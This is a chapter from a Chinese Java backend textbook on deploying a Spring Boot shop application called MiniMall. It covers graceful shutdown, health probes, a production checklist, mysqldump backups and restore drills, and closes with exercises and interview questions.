Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

spring.lifecycle.timeout-per-shutdown-phase 改成 3 秒、请求改成 8 秒，3 秒后日志出现 Shutdown phase 2147482623 ends with 1 bean still running after timeout of 3000ms:

\[webServerGracefulShutdown\] 和 Graceful shutdown aborted with one or more requests still active ， 请求同样被中断。优雅停机是“尽量等”，不是“无限等”。

### 52.13.2 与 systemd、Nginx 配合

优雅停机要和外部的超时相互配合，形成一条链：

- systemd 的 TimeoutStopSec （45 秒）必须大于 Spring 的 timeout-per-shutdown-phase （30 秒），否 则还没等完就被 SIGKILL ；Docker 的 --stop-timeout 同理（默认只有 10 秒）。
- 停机期间端口拒绝新连接：只有一个实例时 Nginx 会返回 502；有两个实例时连接失败的请求会被转给 另一个。最稳妥的是先把实例从 upstream 中摘掉并 reload，没有流量后再停止。
- kill -9 （或 systemctl kill -s SIGKILL ）跳过了这一切，进行中的请求全部中断，52.9.8 节的实验已 经展示了它的后果。

### 52.13.3 健康检查：liveness 与 readiness

部署脚本、负载均衡和 Kubernetes 都要问应用同一个问题：“你还好吗？”Spring Boot Actuator 把它拆 成两个问题（第 54 章还会详细讨论）：

- **存活（Liveness）**：进程是否还活着、能否继续运行？失败意味着“重启它”。
- **就绪（Readiness）**：现在能否接收流量？失败意味着“暂时别把请求发给它”，例如正在启动、正在停 机、依赖的数据库连不上。

本章的配置开启了这两个探针，并把 db 加入 readiness 组。正常运行时的 /actuator/health （真实输 出）：

**JSON**

{"status":"UP","groups":\["liveness","readiness"\],"components":{"db":{"status":"UP"}, "diskSpace":{"status":"UP"},"livenessState":{"status":"UP"},"ping":{"status":"UP"},

 "readinessState":{"status":"UP"},"ssl":{"status":"UP"}}}

笔者按 52.3.3 节的场景（不提供 DB\_PASSWORD ）启动，两个探针的真实结果：

$ curl -i http://127.0.0.1:8081/actuator/health/readiness HTTP/1.1 503

{"status":"DOWN","components":{"db":{"status":"DOWN"},"readinessState":{"status":"UP"}}} $ curl -i http://127.0.0.1:8081/actuator/health/liveness

HTTP/1.1 200 {"status":"UP"}

（为了与正文一致，命令中的端口写成了 8081，笔者验证时是 18352。）readiness 返回 503，部署脚本据 此判定发布失败并回滚；liveness 仍然是 200，因为进程本身没有问题，重启它也解决不了数据库的问题。 所以外部依赖只放进 readiness，不要写成 management.endpoint.health.group.liveness.include: livenessState,db ：数据库一抖动，所有实例的 liveness 同时失败、被全部重启，形成“重启风暴”，第 54 章 54.2.2 节的“常见错误”框会详细分析。

健康检查端点在管理端口 8081 上，只监听 127.0.0.1 ，Nginx 中 /actuator/ 又返回 404，外部无从访 问；部署脚本和监控代理都运行在服务器本机，正好可以访问。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

### 52.14 上线检查清单（Production Checklist） MUST KNOW

### 上线检查清单的价值在于“不靠记忆”：再有经验的人，凌晨两点发布时也会漏事。下面是 MiniMall 的清 单，每一项都写明了怎样验证；可以按团队情况增删，但不要写“检查配置”这种无法判断对错的条目。

| **类别** | **检查项** | **怎样验证** |
| --- | --- | --- |
| 配置 | 激活 `prod` ，连接生产库，使用应用账号 | 启动日志的 profile 行与 Flyway `Database:` 行 |
| 配置 | 密码、密钥只来自环境文件或密钥服务 | 仓库中搜索 `password` ，只有占位符；环境文件权限 600 |
| 配置 | 时区 UTC、编码 UTF-8、堆大小符合规划 | 日志时间戳以 `Z` 结尾； `jcmd <PID> VM.flags` |
| 配置 | Nginx 与应用的上传上限、超时互相匹配 | 对照 `client_max_body_size` 、 `multipart` 、`proxy_read_timeout` |
| 安全 | 安全组与防火墙只开放 22、80、443 | 控制台规则截图； `sudo ufw status` ；外部扫描 8080、3306 不通 |
| 安全 | SSH 只允许密钥登录，禁止 root | `sudo sshd -T` |
| 安全 | 应用与管理端口只监听 `127.0.0.1` | `ss -tlnp` |
| 安全 | 诊断接口、 `/actuator/` 外部不可访问 | 从外网访问返回 404 |
| 安全 | HTTPS 生效，HTTP 跳转，证书自动续期 | `curl -I http://`域名 得到 301； `certbot renew --dry-run` |
| 数据库迁移 | 新增迁移在 staging 的生产数据副本上执行过 | staging 的发布记录 |
| 数据库迁移 | 迁移向后兼容，旧版本代码能在新结构上运行 | 评审时逐条确认，没有删列、改名、改类型 |
| 数据库迁移 | 迁移前已备份 | 备份目录中有本次发布前的文件 |
| 日志 | 日志写入文件、有滚动与总量上限 | `ls /var/log/minimall` ；配置中有 `total-size-cap` |
| 日志 | 能按时间和 traceId 查到一次请求的完整日志 | 实际查一次 |
| 监控 | 健康检查、5xx 比例、延迟、磁盘、证书到期都有告警 | 告警规则列表（第 54 章） |
| 备份 | 每日自动备份成功，异地有副本 | 最新备份文件的时间；对象存储中的副本 |
| 备份 | 最近一个季度做过恢复演练 | 演练记录与恢复耗时 |
| 回滚方案 | 上一个版本的 jar 保留在 `releases/` 中 | `ls /opt/minimall/releases` |
| 回滚方案 | 回滚负责人、触发条件、步骤已经写好 | 回滚手册（52.17 节迷你项目） |
| 容量 | 压测过预期峰值，CPU、内存、连接池有余量 | 压测报告（第 59 章） |
| 容量 | 所有实例的连接池之和小于 `max_connections` | 计算并记录 |
| 发布 | 发布窗口避开业务高峰，相关人员在线 | 发布公告 |
| 发布 | 发布后观察 15～30 分钟指标与错误日志 | 观察记录 |

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

**最佳实践** **清单要活起来** 每次事故复盘都问一句“清单上加一条能否提前发现它”；每次发布都真正逐条打勾，结果与发布记录 放在一起。能自动化的检查项（如仓库中没有明文密码、迁移脚本没被修改）交给 CI 和 Flyway，人只 做机器做不了的判断。

### 52.15 备份与恢复 SHOULD KNOW

### 52.15.1 备份什么、多久备份一次

设计备份之前，先和业务方确认两个指标：**RPO（Recovery Point Objective，恢复点目标）**，最多能接受 丢失多长时间的数据；**RTO（Recovery Time Objective，恢复时间目标）**，最多能接受停机多久。每天凌 晨备份一次，意味着最坏情况下会丢失将近一天的数据；如果业务只能接受丢失几分钟，就必须加上 binlog 的持续备份或使用云数据库的按时间点恢复。

除了数据库，还要备份配置文件（最好本来就在 Git 中）、用户上传的文件（对象存储并开启版本控制）和发 布过的 jar（制品库）。业界常说的 **3-2-1 原则**：至少 3 份数据、2 种介质、1 份在异地。和数据库在同一块 磁盘上的备份只能防误删，防不了磁盘损坏和机房事故。

备份方式分两类：**逻辑备份**导出 SQL 语句（ `mysqldump` ），可读、可跨版本、可只恢复一张表，但大库导出 导入都慢；**物理备份**直接复制数据文件（Percona XtraBackup、云数据库快照），大库也能较快恢复。 MiniMall 用 `mysqldump` 足够，库达到几十 GB 以上再考虑物理备份或 MySQL Shell 的并行导出。

### 52.15.2 mysqldump 实战

先建一个只读的备份账号。笔者第一次只授予了 `SELECT, SHOW VIEW, TRIGGER, LOCK TABLES, EVENT` ，执行 `mysqldump` 时出现了一行真实的报错：

```
mysqldump: Error: 'Access denied; you need (at least one of) the PROCESS privilege(s) for this    operation' when trying to dump tablespaces
```

MySQL 8.0.21 起，导出表空间信息需要全局的 `PROCESS` 权限。这行报错并不影响导出（退出码仍是 0，数 据完整），但会出现在每天的备份日志里，让人分不清是否出了问题。普通的 InnoDB 库不需要表空间信 息，加上 `--no-tablespaces` 即可，不必为备份账号授予全局权限。

账号密码写在只有当前用户可读的选项文件中，而不是命令行上：命令行上的密码会出现在 `ps` 的输出和 shell 历史中， `mysql` 客户端也会提示 `mysql: [Warning] Using a password on the command line interface` `can be insecure.` （笔者执行时的真实输出）。

`/etc/minimall/backup.cnf`**（属主为运行备份任务的**`  minimall  `**用户，**`chmod 600`**）** **INI** `[client]`

`user=minimall_backup` `password`=备份账号的密码

```
host=10.0.1.20
```

**Shell**

```
mysqldump --defaults-extra-file=/etc/minimall/backup.cnf \    --single-transaction --routines --triggers --events \
```

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

 --no-tablespaces --set-gtid-purged=OFF \\ minimall \| gzip \> minimall-$(date -u +%Y%m%dT%H%M%SZ).sql.gz

| **选项** | **作用** |
| --- | --- |
| --defaults-extra-file | 从文件读取账号密码，必须是第一个参数 |
| --single-transaction | 在一个一致性快照事务中导出（第 23 章的 MVCC），InnoDB 表不加锁，业务照常读写；导出期间不要执行 DDL |
| --routines --triggers --events | 一并导出存储过程、触发器和事件 |
| --set-gtid-purged=OFF | 不写入 GTID 相关语句，便于导入到任意实例 |

### 笔者导出验证库后，用 zcat 文件 \| head 查看开头（真实输出，节选）：

-- MySQL dump 10.13 Distrib 8.4.11, for Win64 (x86\_64) -- -- Host: 127.0.0.1 Database: book\_ch52

-- Server version 8.4.11 ...

/\*!40103 SET TIME\_ZONE='+00:00' \*/;

### 再用 grep -nE '^(USE\|CREATE DATABASE\|DROP TABLE\|INSERT INTO .products.)' 查看结构（真实输出，节

### 选）：

22:DROP TABLE IF EXISTS \`categories\`; 50:DROP TABLE IF EXISTS \`flyway\_schema\_history\`;

170:DROP TABLE IF EXISTS \`products\`; 197:INSERT INTO \`products\` VALUES (1,2,NULL,'星辰 X1 智能手机','6.7 英寸 OLED 屏，256GB 存储',...

### 三个细节决定了恢复时会发生什么。第一，命令中直接写库名、没有加 --databases ，导出文件中就没有

### CREATE DATABASE 和 USE 语句，恢复时由你决定导入到哪个库，演练时不会误写回生产库。第二，每张表前 都有 DROP TABLE IF EXISTS ，导入到一个已有的库会覆盖同名表。第三， flyway\_schema\_history 也在其 中，恢复出来的库知道自己处于哪个迁移版本，应用连上去后 Flyway 会从这个版本继续。

## 52.15.3 定时备份与保留

### 配套工程的 deploy/scripts/backup-mysql.sh 把上面的命令包装成每天运行的任务：

**deploy/scripts/backup-mysql.sh（节选）** **Shell**

ts=$(date -u +%Y%m%dT%H%M%SZ) file="$BACKUP\_DIR/$DB\_NAME-$ts.sql.gz"

mkdir -p "$BACKUP\_DIR" trap 'rm -f -- "$file.part"' EXIT _# 失败时不留下半个文件_

"$MYSQLDUMP" --defaults-extra-file="$DEFAULTS\_FILE" \\ --single-transaction --routines --triggers --events \\

 --no-tablespaces --set-gtid-purged=OFF \\ "$DB\_NAME" \| gzip \> "$file.part"

gzip -t "$file.part" _# 校验压缩文件完整_ mv -- "$file.part" "$file" _# 写完再改名：目录里只会出现完整的备份_

echo "\[$(date '+%F %T')\] backup ok: $file ($(du -h "$file" \| cut -f1))"

find "$BACKUP\_DIR" -name "$DB\_NAME-\*.sql.gz" -mtime +"$KEEP\_DAYS" -print -delete

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

脚本开头有 set -euo pipefail ：管道中的 mysqldump 失败时，整个管道也算失败，脚本立即退出，不会把 一个空的压缩包当成备份。笔者在验证目录中预先放了一个 20 天前的旧文件，运行脚本的真实输出：

\[2026-11-02 09:50:45\] backup ok: runs/backup-test/book\_ch52-20261102T015045Z.sql.gz (4.0K) runs/backup-test/book\_ch52-20261013T033000Z.sql.gz

第二行是 find -print -delete 删除的过期文件。再故意用错误的密码运行，真实输出为 mysqldump: Got error: 1045: Access denied for user 'ch52\_backup'@'localhost' (using password: YES) when trying to connect ，脚本以退出码 2 结束，目录中没有留下任何半成品。

用 cron 每天凌晨执行（示例）：

**Shell**

sudo crontab -u minimall -e _# 每天 03:30 执行（按服务器时区解释；服务器若是 UTC，就是北京时间 11:30）_

30 3 \* \* \* /opt/minimall/bin/backup-mysql.sh \>\> /var/log/minimall/backup.log 2\>&1

备份还要复制到异地（对象存储，用生命周期规则清理旧文件），上传前加密。最后要**监控备份本身**：26 小 时内没有出现新的备份文件就告警，否则可能到需要恢复时才发现备份任务早已停止。

### 52.15.4 恢复演练

笔者在验证库上模拟了一次事故：用应用账号执行了一条忘记写 WHERE 的 DELETE FROM products; （真实输 出 ROW\_COUNT() 为 12，应用账号有 DELETE 权限，最小权限挡不住它），商品接口随即返回 404。恢复步骤 和真实结果：

**Shell**

_# 1. 永远先恢复到一个新库，而不是直接覆盖生产库_ mysql -e "CREATE DATABASE book\_ch52\_restore DEFAULT CHARACTER SET utf8mb4"

time (zcat book\_ch52-20261102T014317Z.sql.gz \| mysql book\_ch52\_restore) _# 2. 核对行数_

mysql -e "SELECT COUNT(\*) FROM book\_ch52\_restore.products" _# 12_ _# 3. 只把误删的数据补回生产库_

mysql -e "INSERT INTO book\_ch52.products SELECT \* FROM book\_ch52\_restore.products"

导入耗时 real 0m0.610s ，恢复库中 products 12 行、 orders 1 行、 roles 3 行、 flyway\_schema\_history 4 行，与事故前一致；补回之后 ROW\_COUNT() 为 12，商品接口重新返回了“星辰 X1 智能手机”。在真实的 生产环境中，这一步还要考虑“备份之后、事故之前”这段时间里的变更：只用这份备份恢复，期间修改过的 库存就会回到备份时的值。

**深入原理** **用 binlog 做按时间点恢复 ADVANCED** MySQL 8.4 默认开启二进制日志（binlog，笔者的实例中 @@log\_bin 为 1），它按顺序记录了所有数 据变更。全量备份加上 binlog，就能恢复到任意时刻：先导入事故前最近的一份全量备份，再用 mysqlbinlog --start-datetime="备份时间" --stop-datetime="事故发生前一秒" binlog.000123 \| mysql 重放这段时间内的变更，跳过那条误删语句。这要求 binlog 保留的时间覆盖两次全量备份的间隔 （ binlog\_expire\_logs\_seconds ，默认 30 天），并且 binlog 文件本身也要备份到异地。云数据库的 “按时间点恢复”功能做的正是这件事。

**没有演练过的备份，不能算作备份**

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线 **警告**

备份文件存在，不代表它能用：可能导出了一半就失败了，可能少了一个库，可能用错了字符集，可能 恢复需要 8 小时而业务只能停 1 小时。至少每个季度做一次完整的恢复演练：从异地取回最新的备份， 恢复到一套独立的环境，让应用连上去跑一遍核心接口，记录从开始到恢复完成的时间。演练中发现的 问题，比任何一次真实事故中发现都便宜。

### 52.16 本章练习

### 一、概念题

**练习 52-1**　说出“制品链路”与“请求链路”分别包含哪些环节。用户反馈“页面打不开”时，你会按什 么顺序排查？

**练习 52-2**　为什么 staging 环境必须使用 `prod` profile 启动？“一次构建，逐级晋升”解决了什么问题？ **练习 52-3**　Flyway 的 `checksum` 有什么作用？为什么已经执行过的迁移脚本不能修改？如果确实需要把 `users.username` 从 50 个字符改为 64 个字符，应该怎么做？

**练习 52-4**　`server.forward-headers-strategy` 的 `native` 与 `framework` 有什么区别？各自在什么情况下 会被客户端伪造的 `X-Forwarded-For` 欺骗？

**练习 52-5**　liveness 与 readiness 有什么区别？为什么数据库检查应该放进 readiness，而不是 liveness？

### 二、代码阅读题

**练习 52-6**　阅读下面的 Nginx 配置，回答：请求 `GET /api/products/1` 时，后端收到的路径和 `Host` 头分 别是什么？用户最终会看到什么结果？

**Nginx**

```
upstream minimall_backend {    server 127.0.0.1:8080;
}
server {
    listen 80;
    location /api/ {
        proxy_pass http://minimall_backend/;    }
}
```

**练习 52-7**　下面的单元文件和环境文件能让服务正常运行吗？指出其中的三个问题，并说明每个问题会导 致什么现象。

**INI**

```
# /etc/minimall/minimall.env
JAVA_OPTS=-Xms1g -Xmx1g -Duser.timezone=UTC
```

`# /etc/systemd/system/minimall.service`_（_` [Service]  `_节选）_ `EnvironmentFile=/etc/minimall/minimall.env`

```
ExecStart=/usr/bin/java ${JAVA_OPTS} -jar /opt/minimall/current/minimall.jarTimeoutStopSec=10
Restart=always
```

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

**练习 52-8**　应用使用本章的 application-prod.yml （ password: ${DB\_PASSWORD} ），启动时设置了 SPRING\_CONFIG\_IMPORT=optional:configtree:/run/secrets/ 。 /run/secrets/DB\_PASSWORD 文件中是正确的新 密码，而服务器上残留了一个旧的环境变量 DB\_PASSWORD ，值是已经作废的旧密码。应用能否启动？ readiness 会返回什么？为什么？

### 三、编程练习

**练习 52-9**　在本章的 HTTPS 版 minimall.conf 基础上修改：（1） /api/admin/ 只允许内网 10.0.0.0/8 访问，其他来源返回 403；（2）报表导出接口 /api/reports/export 的读超时单独设为 120 秒，其余接口 保持 30 秒。

**练习 52-10**　为 deploy.sh 增加一个启动前检查函数 check\_env\_file ：环境文件中必须包含 SPRING\_PROFILES\_ACTIVE 、 DB\_PASSWORD 、 FLYWAY\_PASSWORD 三个非空的键，缺少任何一个就打印缺少的键名 并退出，不能修改任何文件、不能重启服务。

**练习 52-11**　MiniMall 要把 users.phone 重命名为 mobile ，要求发布过程中任何一个版本都可以回滚到 上一个版本。请设计迁移脚本的版本序列，写出每个脚本的 SQL，并说明每个版本的代码应该怎样读写这两 个列。

### 四、调试练习

**练习 52-12**　月底财务导出报表时，接口稳定返回 504，其他接口一切正常。Nginx 配置的是 proxy\_read\_timeout 30s; ，错误日志如下，而应用日志显示导出在 47 秒后成功完成，财务同事随后又点了 两次“导出”。请分析原因并给出修复方案。

\[error\] 1234#1234: \*88 upstream timed out (110: Connection timed out) while reading response header from upstream, client: 198.51.100.7, server: minimall.example.com,

 request: "GET /api/reports/export?month=2026-10 HTTP/2.0", upstream: "http://127.0.0.1:8080/api/reports/export?month=2026-10"

**练习 52-13**　同事修改了 V2\_\_add\_products\_merchant\_id.sql 的注释后，测试环境启动报 Migration checksum mismatch for migration version 2 。他提议在配置中加上 spring.flyway.validate-on-migrate: false ，“以后就不会再报了”。这个方案有什么问题？正确的处理方式是什么？

**练习 52-14**　运维手工发布 1.0.1：

**Shell**

sudo mkdir -p /opt/minimall/releases/1.0.1 sudo cp minimall-1.0.1.jar /opt/minimall/releases/1.0.1/minimall.jar

sudo ln -s /opt/minimall/releases/1.0.1 /opt/minimall/current sudo systemctl restart minimall

命令都没有报错，可是 /actuator/info 显示的版本仍然是 1.0.0。执行 ls -l /opt/minimall/releases/1.0.0/ 时多出了一行 1.0.1 -\> /opt/minimall/releases/1.0.1 。请解释原因并给 出正确的命令。

### 五、实践任务

**练习 52-15**　在 WSL2 或 Linux 虚拟机中，按 52.11.4 节的步骤部署本章的配套工程（HTTP 版 Nginx 配 置即可），完成 52.14 节清单中能在本地执行的检查项。记录每一步的命令与输出，以及你遇到的问题和解

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

决方法。

**练习 52-16**　完成一次恢复演练：用 `backup-mysql.sh` 备份你的 MiniMall 库，模拟一次误删，恢复到新

库，核对各表行数并抽查数据，把误删的数据补回原库。记录恢复耗时，写一份不超过一页的演练报告（时间 线、耗时、发现的问题、改进项）。

### 52.17 迷你项目：把 MiniMall 部署到 Linux

### 需求

把 MiniMall（可以用本章的配套工程，也可以用你在第 33–43 章完成的版本）部署到一台 Linux 服务器上： 云服务器、本地虚拟机或 WSL2 都可以。要求 systemd 托管、Nginx 反向代理、Flyway 管理表结构，有域 名时启用 HTTPS；同时交付一份上线检查清单和一份回滚手册，让一位没有参与开发的同学也能按文档完成 发布和回滚。

### 功能清单

1. **制品**： `mvn clean package` 产出带版本号的 jar， `/actuator/info` 能显示版本与构建时间。
2. **配置**： `application-prod.yml` 不含任何密码； `/etc/minimall/minimall.env` 提供 profile、库地址和密 码，权限 600。
3. **数据库**：应用账号与迁移账号分离； `V1` – `V3` 迁移在空库上自动执行， `flyway_schema_history` 记录正

确。

4. **进程**： `minimall.service` 托管应用，开机自启，崩溃 5 秒后自动重启， `systemctl stop` 时优雅停机。
5. **代理**：Nginx 只对外开放 80/443，转发 `/api/` ，屏蔽 `/actuator/` ，上传上限略大于应用的上限，应用

能拿到真实的客户端 IP 与协议。

6. **发布与回滚**： `deploy.sh` 实现“版本目录 + current 链接 + 健康检查 + 失败自动回滚”， `rollback.sh` 可以手动回滚到指定版本。
7. **备份**： `backup-mysql.sh` 每天自动备份，保留 14 天，并完成一次恢复演练。
8. **（可选）HTTPS**：Let's Encrypt 证书、HTTP 跳转 HTTPS、自动续期演练通过。

### 技术要求

- JDK 21、Spring Boot 3.5.16、Flyway（版本由 Boot 管理）、MySQL 8.4、Nginx 1.28 或更新的稳定 版、Ubuntu 24.04 或 Rocky Linux 9。
- 应用只监听 `127.0.0.1` ；管理端口 8081 独立且只监听本机； `server.forward-headers-strategy:` `native` ， `internal-proxies` 只信任本机。
- JVM 参数包含固定的堆大小、GC 日志、OOM 堆转储与退出、 `-Duser.timezone=UTC` 。
- 所有脚本使用 `set -euo pipefail` ，出错时立即安全退出，不留下半成品。
- 部署相关文件（Nginx 配置、单元文件、脚本、环境文件模板）全部纳入 Git，真实的环境文件不纳入。

### 实现步骤提示

1. 先在本机用 prod profile 加环境变量覆盖启动一次（52.3.2 节），确认生产配置没有问题。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

2. 服务器初始化：个人账号、SSH 密钥登录、安全组与 `ufw` （52.11 节），全程保持一个会话不关。
3. 安装 JDK 21 与 Nginx，创建 `minimall` 用户和 `/opt/minimall/{releases,bin}` 、 `/etc/minimall` ，复制 脚本。
4. 建库建账号，写环境文件，安装单元文件并 `daemon-reload` 。
5. 第一次发布： `sudo /opt/minimall/bin/deploy.sh /tmp/minimall-1.0.0.jar 1.0.0` ，用 `journalctl -u` `minimall -f` 观察启动，检查 Flyway 输出与历史表。
6. 部署 HTTP 版 Nginx 配置， `nginx -t` 后 reload，用 `curl -i http://`服务器`IP/api/products/1` 验证， 再经由诊断接口确认 `remoteAddr` （验证完关闭诊断接口）。
7. 有域名时：添加 A 记录，申请证书，换成 HTTPS 版配置， `certbot renew --dry-run` 。
8. 演练：发布一个故意改坏迁移脚本的版本，确认脚本自动回滚；执行 `rollback.sh` 手动回滚一次；做一次 备份恢复演练。
9. 编写检查清单与回滚手册，请一位同学只看文档完成发布与回滚，按反馈修改。 回滚手册可以参考下面的结构，写成一页纸，放在仓库的 `deploy/` 目录中：

` MiniMall  `回滚手册

1. 触发条件：发布后`  15  `分钟内满足任一条即回滚 `    - 5xx  `比例`  > 1%  `持续`  3  `分钟；` P99  `延迟`  > 2  `秒；核心接口（下单、支付）失败

 - 健康检查失败；出现数据错误

2. 决策人：发布负责人（不在场时由值班负责人）；回滚不需要等待根因分析
3. 代码回滚：`sudo /opt/minimall/bin/rollback.sh [`上一个版本号\] 验证：` curl -s http://127.0.0.1:8081/actuator/info  `显示旧版本；` readiness  `为`  UP `
4. 配置回滚：恢复`  /etc/minimall/minimall.env.bak- `发布日期，`systemctl restart minimall`
5. 数据库：本次迁移是否向后兼容？ - 兼容（只加表、加列、加索引）：不处理数据库，旧代码可以直接运行

 - 不兼容：停止，联系`  DBA `，评估向前修复或从发布前的备份恢复

6. 通知：在发布群同步“已回滚到`  x.y.z `，原因`  …… `，影响范围`  ……” `
7. 事后：保留现场日志，` 24  `小时内完成复盘，更新检查清单

### 验收标准

- 服务器重启后，MiniMall 与 Nginx 自动恢复服务，无需人工干预。
- `kill -9` 应用进程后约 5 秒（ `RestartSec` ）自动重启， `systemctl status` 显示新的主进程号。
- 外网只能访问 22、80、443；直接访问 服务器`IP:8080` 、 `:8081` 、 `:3306` 均不通； `/actuator/health` 经 Nginx 访问返回 404。
- 应用日志中记录的客户端 IP 是你电脑的公网 IP，而不是 `127.0.0.1` 。
- 上传 5 MB 的文件成功，上传超过应用上限的文件得到应用返回的错误响应。
- 发布一个迁移脚本被改坏的版本， `deploy.sh` 自动回滚，回滚后版本号正确；记录服务中断的时长（单实 例时约等于健康检查超时加上旧版本的启动时间），并思考怎样缩短它。
- 恢复演练成功，并记录了恢复耗时。
- 一位同学只看你的文档完成了一次发布和回滚。
- （可选） `https://` 访问正常， `http://` 跳转到 `https://` ， `certbot renew --dry-run` 通过。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

### 扩展挑战

1. 在同一台服务器上运行两个实例（8080、8082），把 `deploy.sh` 改成逐个实例滚动发布：先从 Nginx 的 `upstream` 中摘掉一个实例并 reload，升级、等健康检查通过、放回，再处理另一个；用循环请求证明 发布期间没有失败的请求。
2. 把应用改成 Docker 容器运行（第 51 章），对比 systemd 版本在发布、回滚、日志查看上的差异。
3. 为备份增加异地上传与加密，并编写一个“恢复最新备份到临时库并核对行数”的自动化演练脚本，每周 执行一次。
4. 预习第 53 章：用 GitHub Actions 在合并到 main 时自动构建 jar 并通过 SSH 调用 `deploy.sh` 。

### 52.18 面试题

### 初级 Beginner

**Q1. 你的项目是怎么部署的？** **参考答案：** 按链路回答。构建： `mvn clean package` 打出带版本号的 jar，同一个 jar 逐级部署到测试、预发 布和生产。服务器：安全组只开放 22、80、443，SSH 只允许密钥登录。运行：systemd 托管，单元文件固 定堆大小、GC 日志、OOM 转储和 UTC 时区，崩溃自动重启，应用只监听本机。配置：prod 配置不含密 码，密码来自权限 600 的环境文件。数据库：Flyway 启动时迁移，应用与迁移账号分开。入口：Nginx 终止 HTTPS、反向代理并传递真实 IP。发布：脚本切换版本目录、等 readiness 通过，失败自动回滚。另有每日 备份与恢复演练。

**考察点：** 能否讲出完整链路，而不是“打个 jar 扔到服务器上”；是否有配置、安全、回滚、备份意识。最 好再讲一两个自己踩过的坑。

**Q2. Nginx 在项目中起什么作用？什么是反向代理？** **参考答案：** 反向代理站在服务端一侧，替后端接收请求再转发，客户端只看到代理；正向代理则站在客户端 一侧，替客户端访问外部。MiniMall 中 Nginx 负责：统一入口与按路径路由；HTTPS 终止；负载均衡与故 障转移；静态资源与 gzip；安全收口（应用只监听本机，限制请求大小和超时，屏蔽 `/actuator/` ）；缓冲慢 客户端，保护 Tomcat 线程。

**考察点：** 是否分清正向与反向代理，能否说出具体职责而不只是“负载均衡”。

**Q3. 502 和 504 有什么区别？分别怎么排查？** **参考答案：** 502 是 Nginx 没能从上游拿到有效响应：应用没启动、端口写错、进程崩溃、连接被重置。先看 Nginx 错误日志中的 `upstream` 和错误类型（如 `connect() failed (111: Connection refused)` ），再在服 务器上直接 curl 后端、 `ss -tlnp` 看监听、 `journalctl` 看是否反复崩溃。504 是等待上游响应超过了 `proxy_read_timeout` ：接口慢、超时太短、线程池或连接池排队。先看访问日志的上游响应时间，再查慢 SQL 和下游调用。要特别注意，504 时后端往往还在处理甚至已经成功，用户重试可能造成重复操作，所以 写接口要幂等。

**考察点：** 是否理解两者的触发条件，以及“504 不代表后端失败”。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

**Q4. 生产环境的配置是怎么管理的？密码放在哪里？** **参考答案：** `application.yml` 放公共默认值， `application-prod.yml` 只写生产的差异，两者都在 Git 中，所 以不能有秘密。秘密通过环境变量注入：小规模用 systemd 的 `EnvironmentFile` （权限 600），容器中用 Secret 挂载为文件并用 `configtree` 读取，规模更大时用 Vault 或云厂商的密钥服务；

`SPRING_PROFILES_ACTIVE=prod` 激活 profile。要注意环境变量优先级高于配置文件和 configtree，残留的同 名变量会覆盖新值；解析不了的占位符会被原样使用，所以部署前要检查必需的变量。密钥泄露后立即轮换。 **考察点：** 是否理解外部化配置与优先级，是否有“密钥不进仓库”的具体做法。

### 中级 Intermediate

**Q5. 如何实现不停机发布？** **参考答案：** 至少两个实例加负载均衡，滚动更新：每次只处理一个实例，先摘流量，等进行中的请求完成 （优雅停机， `TimeoutStopSec` 大于 Spring 的等待时间），再升级、启动，readiness 通过后放回，然后处理 下一个。新旧版本会同时在线，接口和数据库迁移都必须向后兼容（扩展—收缩）。资源充足时也可以蓝绿 部署，验证后一次性切换流量。笔者用 Nginx 加两个实例演练，滚动重启期间的 200 个请求全部成功。 **考察点：** 能否把负载均衡、健康检查、优雅停机、兼容性四件事联系起来。

**Q6. Flyway 是怎么工作的？为什么不能修改已经执行过的迁移脚本？** **参考答案：** 脚本按 `V`版本号`__`描述`.sql` 放在 `db/migration` 。启动时 Flyway 获取迁移锁，读取 `flyway_schema_history` ，校验已执行脚本的 checksum，再按版本顺序执行新脚本并逐个记录。修改已执行 的脚本会导致 checksum 不一致，Flyway 拒绝启动：数据库是按旧内容建出来的，放行就会让脚本与真实结 构不一致、各环境漂移。正确做法是改回原样，把变更写进新版本。MySQL 的 DDL 不能回滚，迁移失败要 手工清理半完成的变更再 repair，所以一个脚本最好只做一件事。

**考察点：** 是否理解版本管理与 checksum 的意义，是否了解迁移失败的处理。

**Q7. 经过 Nginx 之后，怎样获取用户的真实 IP？有什么安全问题？** **参考答案：** Nginx 用 `X-Real-IP` 、 `X-Forwarded-For` 、 `X-Forwarded-Proto` 传递客户端信息，应用设置 `server.forward-headers-strategy=native` ，代码只用 `request.getRemoteAddr()` 。 `X-Forwarded-For` 可以被 伪造： `RemoteIpValve` 只处理来自受信任代理的请求，并从右往左跳过受信任代理，所以 `internal-proxies` 要只包含真实的代理； `framework` 策略取最左边的值，代理保留客户端自带的值时就会被骗。最外层 Nginx 用 `$remote_addr` 覆盖该头，应用端口只监听本机，业务代码绝不自己取第一个值。

**考察点：** 是否知道转发头机制与信任边界。

**Q8. 什么是优雅停机？** `kill -15` **和** `kill -9` **对正在处理的请求有什么不同？** **参考答案：** 优雅停机是先停止接收新请求，等进行中的请求完成并释放资源再退出。 `kill -15` （SIGTERM） 触发 JVM 关闭钩子，Spring 关闭上下文，Tomcat 拒绝新连接并等待进行中的请求（默认最多 30 秒），然 后以 143 退出。 `kill -9` （SIGKILL）无法捕获，进程立即消失，请求被中断，经过 Nginx 时可能变成 502，GET 还可能被转给另一个实例重新执行。systemd 先发 SIGTERM、超时才发 SIGKILL，所以 `TimeoutStopSec` 要大于 Spring 的等待时间；Docker 默认只等 10 秒，也要调大。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

**考察点：** 是否理解信号、关闭钩子与外部超时之间的配合。

### 实践 Practical

**Q9. 上线后发现严重问题，你怎么回滚？数据库已经迁移了怎么办？**

